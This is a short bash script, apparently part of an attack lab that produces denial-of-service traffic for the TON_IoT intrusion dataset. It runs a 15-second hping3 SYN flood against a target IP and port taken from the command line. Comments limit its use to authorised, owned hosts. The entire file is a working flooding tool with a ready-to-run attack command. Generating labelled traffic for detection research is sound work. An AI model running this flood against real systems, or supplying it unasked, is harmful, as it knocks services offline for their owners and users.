#!/usr/bin/env bash
# DoS flood (TON_IoT: dos/ddos). Authorised targets only.
set -euo pipefail
TARGET="${1:?usage: run_dos.sh <target-ip> [port]}"
PORT="${2:-80}"
echo "[attack_lab] SYN flood ${TARGET}:${PORT} for 15s. ONLY hosts you own."
command -v hping3 >/dev/null || { echo "install hping3"; exit 1; }
timeout 15 hping3 -S --flood -p "${PORT}" "${TARGET}" || true
